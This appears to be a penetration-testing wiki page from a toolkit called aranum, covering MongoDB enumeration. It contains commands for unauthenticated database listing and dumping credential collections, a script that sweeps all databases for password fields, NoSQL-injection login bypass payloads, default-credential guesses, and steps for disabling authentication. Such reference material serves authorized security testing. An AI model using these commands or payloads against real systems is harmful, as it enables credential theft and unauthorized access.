---
service: mongodb
title: MongoDB
ports: 27017, 27018
aliases: mongo
---

# MongoDB — quick wins

**When you see it:** 27017/tcp open and `mongo --host H` drops you to a `>` prompt. A
shell prompt alone does **not** prove full authorization — the aranum dispatcher
only treats a credential-free `listDatabases` response as evidence of anonymous
access, and it never tests writes or universal read. Confirm with
`db.adminCommand('listDatabases')`; the common exposure families are legacy
pre-3.6 `bindIp` defaults and modern leaked `--noauth` deployments.

> Authorized testing only. Triage is read-only; steps marked ✏️ write to the target — get
> sign-off before modifying documents or config.

**Decision gate immediately after triage:** if anonymous `listDatabases` succeeds,
prioritise the first 10 non-system DBs and sample their collections (the
dispatcher also caps itself at 10 DBs × 50 collections and skips `admin`,
`local`, `config`). If it is refused, supply `ENUM_USER`/`ENUM_PASS` and rerun
for authenticated users/roles recon; without creds, no users/roles enumeration
happens at all.

<!-- v36_25_ref_begin -->

## Dispatcher reference

Per-dispatcher operator reference, mechanically derived from the shipped registry at cut-time. Regenerate with `python3 scripts/_v36_25_wiki_reference.py`.

### Invocation

```sh
OUT=./out ENUM_USER=... ENUM_PASS=... \
  aranumtoolkit/network/enum-mongo.sh <ip[:port]>
```

- Dispatcher script: `aranumtoolkit/network/enum-mongo.sh` (manual-only: false; opt-in gate required: false).
- Default ports (from wiki frontmatter): `27017, 27018`.
- Environment gates grepped from the dispatcher source:
  - `ENUM_PASS`
  - `ENUM_USER`

### Tool chain

The dispatcher invokes the following external tool families (from `aranumtoolkit/network/dispatchers.json`):
- `database-client`
- `nmap`

### Phase catalog

- **1 / discovery** — MongoDB reachability and version
- **2 / enumeration** — Authentication and DB exposure

### Validation history

Verdicts carried forward from the cumulative sweeps shipped in `aranumtoolkit/network/dispatcher_validation.json` and the two real-network sweep JSONs under `docs/research/`:

- v17 real-daemon sweep (v0.36.17): LIVE-REAL-FINDING.

<!-- v36_25_ref_end -->

## Triage (read-only)
```sh
nmap -sV --script "mongo* and default" -p 27017 H   # version, databases, users
mongo --host H --eval "db.adminCommand({serverStatus:1})" --quiet | head -20
mongo --host H --eval "db.adminCommand('listDatabases')" --quiet
```

## Quick wins

### Enumerate databases and collections
```sh
mongo --host H
# inside the shell:
show dbs
use <DBNAME>
show collections
db.<COLLECTION>.count()
db.<COLLECTION>.find().limit(5).pretty()
```
*Why:* no credentials required on unauth instances; instantly reveals data layout and
volume. Look for collections named `users`, `accounts`, `sessions`, `tokens`, `config`.

### Dump credentials collection
```sh
mongo --host H <DBNAME> --eval \
  'db.<COLLECTION>.find({},{"username":1,"password":1,"email":1}).pretty()' --quiet
```
*Why:* MongoDB stores passwords as plaintext or weakly-hashed strings far more often than
SQL databases; a single collection dump often yields crackable hashes or cleartext.

### Search across all databases for password fields
```sh
mongo --host H --eval '
db.adminCommand("listDatabases").databases.forEach(function(d){
  var mdb = db.getSiblingDB(d.name);
  mdb.getCollectionNames().forEach(function(c){
    var r = mdb.getCollection(c).findOne({$or:[{password:{$exists:true}},{passwd:{$exists:true}},{pass:{$exists:true}}]});
    if(r) print(d.name+"."+c+": "+tojson(r));
  });
});' --quiet
```
*Why:* single sweep finds credential documents without knowing collection names in advance.

### NoSQLi auth bypass (web app, not direct Mongo)
```sh
# POST body — operator injection bypasses equality check
curl -s -X POST http://H/login \
  -d 'username=admin&password[$ne]=x'

# JSON body
curl -s -X POST http://H/api/login \
  -H 'Content-Type: application/json' \
  -d '{"username":"admin","password":{"$ne":"x"}}'
```
*Why:* applications that pass request parameters directly into `find()` queries are
vulnerable to operator injection. `$ne`, `$gt`, `$regex` are the most useful operators.
Works against the web layer, not the Mongo port directly.

### noauth config modification ✏️
```sh
# If you have shell access and root, disable auth entirely:
# Edit /etc/mongod.conf: set security.authorization: disabled (or add --noauth flag)
# Then restart: systemctl restart mongod
```
*Why:* bypasses auth for local post-exploitation lateral movement; leave `authorization:
enabled` (restore backup before leaving).

## aranum helpers
- `aranumtoolkit/network/enum-mongo.sh` — runs `nmap -sV --script "mongodb-info,mongodb-databases"`
  on **port 27017 only** (regardless of what port was given via `--port`), then — if a
  `mongosh`/`mongo` client is installed — attempts a credential-free
  `listDatabases` and emits an anonymous-access finding on success. On the client
  path it uses the operator-supplied port, examines only the first 10 returned
  databases (skipping `admin`/`local`/`config`), and lists at most 50 collections
  per database. Users/roles enumeration happens only when both `ENUM_USER` and
  `ENUM_PASS` are supplied; without a client installed, the dispatcher reports
  only the Nmap service finding. The dispatcher prefers `mongosh` and falls
  back to legacy `mongo`.

## Gotchas
- MongoDB 4.4+ emits a wire-format warning for the legacy OP_QUERY used by the
  default NSE script, and MongoDB 5.0+ removed that wire format entirely —
  **a failed NSE run does not rule out MongoDB** on those versions, check with a
  client.
- Post-4.4 server-side JavaScript / `$where` is disabled by default on new
  deployments; the dispatcher includes an audit hint for ops that enable it.
- MongoDB 3.6+ binds to `127.0.0.1` by default; remote exposure means `bindIpAll: true` or
  an explicit `bindIp` was set — confirm with nmap before assuming it's reachable.
- Port labelling: because the Nmap phase is hardcoded to 27017 but the finding is
  stamped with the operator-supplied port, a service detected on 27017 while
  targeting 27018 will appear mislabelled on the dashboard until the client phase
  re-emits the correct port. Prefer passing the actual port to the dispatcher
  rather than relying on `--port` default 27017.
- `db.auth()` error on `admin` = authentication required; try blank password and common
  defaults (`admin:admin`, `root:root`, `mongo:mongo`) before giving up.
- `--authenticationDatabase admin` required for admin-level commands when creds are known.
- ObjectId timestamp leakage: the first 4 bytes of any `_id` are a Unix timestamp — useful
  for timing-based enumeration of object creation.
- Replica sets: connect to the PRIMARY for writes; secondaries reject writes by default.

## Sources
- HackTricks `27017-27018-mongodb` (ivanversluis/pentest-hacktricks mirror);
  PayloadsAllTheThings NoSQL Injection; mongo-objectid-predict (andresriancho/GitHub).

`mongosh --eval 'db.version()'` returns the detected vendor and version — the dispatcher records this as a product fingerprint line, since 4.x vs 6.x server software changes the whole default-auth story.

<!-- rev10:capabilities:start -->
<!-- synced from enum-mongo.sh @ aranum v0.36.26 on 13DEC2026 by scripts/wiki-sync-capabilities.py — DO NOT HAND-EDIT this block -->

## Capabilities (aranum v0.36.26)

### CLI flags

- `--port`
- `--quiet`
- `--targets`
- `--timeout`

### External tools used

`host`, `mongo`, `mongosh`, `nmap`, `python3`

<!-- rev10:capabilities:end -->

<!-- v8_validation:begin -->
<!-- generated by scripts/inject-v8-validation-content.py — DO NOT HAND-EDIT this block -->

## v8 real-network validation (aranum v0.36.31)

**Kind:** REAL-DAEMON — the v8 sweep brings up a real upstream daemon on an internal Docker network and runs `enum-mongo.sh` against its real IP, exactly as it would run against a live engagement target.

**Image:** `mongo:7`

**Wire-protocol surface:** mongo:7 serves MongoDB on 27017/tcp with no auth (dispatcher's default probe path).

**Live run (13DEC2026 UTC):** verdict `LIVE-REAL-FINDING`, dispatcher rc=`0`, duration `56.33s`, container IP `172.22.0.2`.

The dispatcher produced evidence against the real daemon — the enumeration logic exercised the real wire protocol and parsed a real response, not a captured-response substitute.

<!-- v8_validation:end -->

